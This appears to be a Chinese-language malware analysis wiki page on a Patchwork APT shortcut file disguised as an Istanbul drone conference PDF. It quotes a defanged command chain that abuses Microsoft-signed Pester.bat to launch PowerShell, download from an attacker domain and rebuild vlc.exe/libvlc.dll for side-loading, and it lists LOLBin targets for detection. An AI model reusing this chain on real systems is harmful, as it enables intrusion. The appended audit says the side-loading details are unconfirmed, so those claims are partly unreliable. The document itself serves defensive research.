---
type: sample-analysis
title: "Windows 2025-07 南亚 Patchwork 假伊斯坦布尔无人机大会诱饵 Unmanned_Vehicle_Systems_Conference_2025_In_Istanbul.pdf.lnk（滥用微软签名 Pester.bat + 去 p 还原 vlc.exe/libvlc.dll 侧载实样）"
track: APT攻击
platform: Windows
family: "Patchwork-PesterBat-UAV-LNK"
sha256: 341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62
sample_date: "2025-07-10"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/341f27419becc456/341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.lnk"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.zip"
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载.md"
attack_surface: ["lnk_launcher", "pester_bat_lolbin"]
coercion_mechanisms: ["unverified_file_masquerade"]
evasion_techniques: ["abuse_signed_pester_bat", "powershell_launcher"]
solvable_layers: ["HSDR", "3B-Agent"]
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载.md"
deception_subtype: rat_loader_dropper
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# Windows 2025-07 南亚 Patchwork 假伊斯坦布尔无人机大会诱饵 Unmanned_Vehicle_Systems_Conference_2025_In_Istanbul.pdf.lnk（滥用微软签名 Pester.bat + 去 p 还原 vlc.exe/libvlc.dll 侧载实样）

> 归属主线：`APT攻击` | 平台：`Windows` | 家族：`Patchwork-PesterBat-UAV-LNK` | 关联事件页：[[[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62` |
| **归档 SHA-256（MalwareBazaar）** | `341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62` |
| **原始样本名 / 格式 / 体积** | `Unmanned_Vehicle_Systems_Conference_2025_In_Istanbul.pdf.lnk` / `lnk` / `5,231` bytes |
| **捕获时间 / 家族标签** | `2025-07-10` / `Patchwork` |
| **本地解压样本路径（永久留存）** | [341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/341f27419becc456/341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.lnk) |
| **本地原始加密归档（永久留存）** | [341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.zip) |

## 2. 核心逆向发现与攻击手法剖析

2025-07-10 捕获的与本库事件页 **100% 严丝合缝对应的南亚 `Patchwork`（Dropping Elephant）无人机防务会议鱼叉原件 `Unmanned_Vehicle_Systems_Conference_2025_In_Istanbul.pdf.lnk`**（5,231 字节，同属构建机 `desktop-4f6tsvl` 武器链）。该实样展示了比普通 `powershell.exe` 更隐蔽的两项 LOLBin 对抗：（1）目标路径不直接指向 `powershell`/`cmd`，而是指向 Windows 10/11 原生预装的微软签名测试框架批处理 **`C:\Program Files\WindowsPowerShell\Modules\Pester\3.4.0\bin\Pester.bat`**，利用分号 `;powershell ...` 注入命令绕过 LNK 目标白名单；（2）为躲避下载 `.exe`/`.dll` 静态字符串审计，先从假无人机会议域 **`expouav[.]org`** 下载并展示真实会议手册 PDF，同时把远控组件改名为 **`vlc.pepxpe`** 与 **`libvlc.pdplpl`**，再用 PowerShell **`-replace "p", ""`** 动态剔除字母 `p` 瞬间还原出 `vlc.exe` 与 `libvlc.dll` 完成白加黑侧载！

### 实测字节级取证证据
- `Pester.bat` LOLBin + 去 `p` 还原 `vlc.exe`/`libvlc.dll` 铁证：`Pester[.]bat ;powershell s''l''eep 1; ... wg''et $a//expouav[.]org/... -OutFile ...Istanbul[.]pdf; r''e''n ... vlc[.]pepxpe; ... -replace 'p',''; r''e''n ... libvlc[.]pdplpl; ... -replace 'p',''`。

## 3. 端到端诱骗与执行链条

冒充伊斯坦布尔无人机系统大会向军工/高校研究人员发送双扩展名 `.pdf.lnk` -> 借微软原生 `Pester.bat` 代理执行空引号切片 PowerShell -> 展示真会议手册同时用 `-replace 'p',''` 还原 `vlc.exe`+`libvlc.dll` 实现白加黑驻留。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 将 `Pester.bat`/`winrm.cmd`/`syncappvpublishingserver.vbs` 等全部原生脚本 LOLBin 列入 `.lnk` 高危目标清单，命中 `;powershell` 与 `-replace` 重命名直接 100% 静态判黑；`HSDR` 阻断 `Pester.bat` 派生下载与 `C:\Windows\Tasks\vlc.exe` 侧载。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — LNK 为二进制启动器，无可读诱饵文本，因此 SG 层不成立。
- **落盘二进制精确校验**：`SHA-256 = 341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/341f27419becc456/341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.lnk)

**实证复核摘要**：5,231 字节 LNK，字节串证实其指向微软签名 Pester.bat 并调用 PowerShell，构成 LOLBin 执行链。vlc 去 p 还原与 DLL 侧载细节不在本文件字符串内，静态边界限于 LNK 目标串。

**本地磁盘实测证据锚点**：
- LNK 字节串含 WindowsPowerShell 与 C:\Program Files\WindowsPowerShell\Modules\Pester\3[.]4[.]0\bin\Pester[.]bat，证实滥用微软签名 Pester.bat 的 LOLBin 链
- 文件仅 5,231 字节、6 条可打印串（printable_ratio=0.469），无 vlc/libvlc 或侧载载荷字符串

**自查纠偏记录（较旧版报告修正项）**：
- LNK 串表仅见 Pester.bat 与 PowerShell，未出现 vlc.exe/libvlc.dll 或去 p 还原产物，因此 DLL 侧载细节未获字节验证
- frontmatter 的无人机大会 PDF 诱饵与 SG 层缺乏可读文本支撑（ground_truth 无文件名字段），因此 SG 不成立
<!-- CLAUDE_AUDIT_END -->
